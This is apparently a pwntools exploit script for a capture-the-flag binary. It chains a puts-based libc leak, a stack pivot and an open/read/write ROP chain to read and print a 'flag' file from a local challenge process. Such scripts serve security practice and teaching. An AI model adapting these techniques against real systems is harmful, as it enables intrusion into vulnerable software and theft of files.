from pwn import *

context.arch = 'amd64'
context.log_level = 'DEBUG'

libc = ELF('./libc.so.6')
elf = ELF('./pwn')

pop_rsi_off = 0x110b7d
pop_rdx = 0x401168
pop_rdi = 0x401166
lea_ret = 0x40120c
ret = 0x40101a
puts_plt = elf.plt['puts']
puts_got = elf.got['puts']
main_addr = elf.sym['main']
chain = 0x4048e0
final = 0x404500
flagstr = 0x404400

p = process("./pwn")

p.recvuntil(b'welcome\n')
payload = p64(pop_rdi) + p64(puts_got) + p64(puts_plt) + p64(main_addr)
payload = payload.ljust(0x48,b'\x00')
p.send(payload)
p.recvuntil("up!\n")
payload = b'a'*0x10 + p64(chain-0x8) + p64(lea_ret)
p.send(payload)
puts_addr = u64(p.recvline()[:-1].ljust(8,b'\x00'))

libc.address = puts_addr - libc.sym['puts']
pop_rsi = pop_rsi_off + libc.address

payload = p64(pop_rdi) + p64(0) + p64(pop_rsi) + p64(final-0x8) + p64(pop_rdx) + p64(0x200) + p64(libc.sym['read']) + p64(main_addr) + p64(0)
p.send(payload)
payload = b'a'*0x10 + p64(chain-0x8) + p64(lea_ret)
p.send(payload)

orw =  b'flag\x00\x00\x00\x00' + p64(pop_rdi) + p64(final-0x8) + p64(pop_rsi) + p64(0) + p64(libc.sym['open'])
orw += p64(pop_rdi) + p64(3) + p64(pop_rsi) + p64(flagstr) + p64(pop_rdx) + p64(0x30) +p64(libc.sym['read'])
orw += p64(pop_rdi) + p64(1) + p64(pop_rsi) + p64(flagstr) + p64(pop_rdx) + p64(0x30) +p64(libc.sym['write'])
orw = orw.ljust(0x200,b'\x00')
p.send(orw)

payload = payload.ljust(0x48,b'\x00')
p.send(payload)
p.recvuntil("up!\n")
payload = b'a'*0x10 + p64(final-8) + p64(lea_ret)
p.send(payload)

p.interactive()





